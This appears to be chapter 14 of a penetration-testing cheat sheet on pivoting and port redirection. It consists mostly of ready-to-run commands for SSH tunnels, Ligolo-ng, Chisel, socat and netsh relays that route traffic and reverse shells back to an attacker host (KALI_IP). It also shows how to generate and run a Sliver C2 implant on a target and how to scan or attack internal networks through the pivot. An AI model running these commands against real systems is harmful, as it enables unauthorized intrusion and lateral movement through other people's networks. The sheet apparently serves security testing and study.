# 14 — Pivoting & Port Redirection

[← Back to index](README.md)

## 14.1 SSH Tunneling

```bash
# Local port forward — access internal service through SSH
ssh -L 9090:INTERNAL_TARGET:80 user@PIVOT_HOST
# Now: curl http://localhost:9090/  -> reaches INTERNAL_TARGET:80

# Dynamic SOCKS5 proxy
ssh -D 1080 -fNT user@PIVOT_HOST
# Configure proxychains: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn INTERNAL_TARGET
proxychains crackmapexec smb 10.x.x.0/24

# Remote port forward — catch reverse shell from deep network
ssh -R 4444:127.0.0.1:4444 user@PIVOT_HOST
# Payload on deep network connects to PIVOT_HOST:4444 -> reaches Kali:4444

# Multi-hop
ssh -J user@HOP1 user@HOP2
ssh -L 8080:INTERNAL:80 -J user@HOP1 user@HOP2
```

## 14.2 Ligolo-ng (Best Pivoting Tool)

```bash
# Kali: setup TUN interface and start proxy
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601 &

# On pivot host (Linux):
./ligolo-agent -connect KALI_IP:11601 -ignore-cert -retry

# On pivot host (Windows):
.\ligolo-agent.exe -connect KALI_IP:11601 -ignore-cert -retry
```

```bash
# Ligolo console: select session and start tunnel
ligolo >> session
ligolo >> 1
[Agent] >> ifconfig     # See internal network
[Agent] >> start
```

```bash
# Kali: add route to internal network
sudo ip route add 10.10.x.0/24 dev ligolo

# Now access internal network directly from Kali!
nmap -sV 10.10.x.5
```

```bash
# Disable IPv6 address from tun0 in case
sudo sysctl -w net.ipv6.conf.all.disable_ipv6=1
sudo sysctl -w net.ipv6.conf.default.disable_ipv6=1
[OR]
sudo sysctl -w net.ipv6.conf.tun0.disable_ipv6=1

# Re-enable 
sudo sysctl -w net.ipv6.conf.all.disable_ipv6=0
sudo sysctl -w net.ipv6.conf.default.disable_ipv6=0
[OR]
sudo sysctl -w net.ipv6.conf.tun0.disable_ipv6=0
```

```bash
# Add listener for reverse shells from internal network
[Agent] >> listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444
```

## 14.3 Chisel & socat

```bash
# Chisel reverse SOCKS proxy
# Kali (server):
chisel server --reverse -p 8080
# Pivot (client):
./chisel client KALI_IP:8080 R:socks
proxychains nmap -sT INTERNAL_TARGET

# socat port relay
socat TCP-LISTEN:4444,fork TCP:KALI_IP:4444 &
# Deep target connects to pivot:4444 -> relayed to Kali:4444
```

```powershell
# Windows: netsh port proxy
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=INTERNAL_TARGET
```

## 14.4 Sliver C2

```bash
# Generate a Windows Implant 
generate --mtls KALI_IP:443 --os windows --save /tmp/pivot.exe

# Upload to target machine 
mtls -L KALI_IP -l 443
jobs 

# Then run from Target
./pivot.exe 

sessions 
sessions -i [session_id]
shell

# If exit from shell
Ctrl + d

# Pivot to internal network. Make sure proxychain configured. 
socks5 start

# Another terminal
proxychains -q nmap 
sudo proxychains -q nmap -sT -p80 -pn TARGET_IP
```

---

[← Prev: 13 — Active Directory Attacks](14-active-directory-attacks.md) | [Next: 15 — Metasploit Framework →](16-metasploit-framework.md)
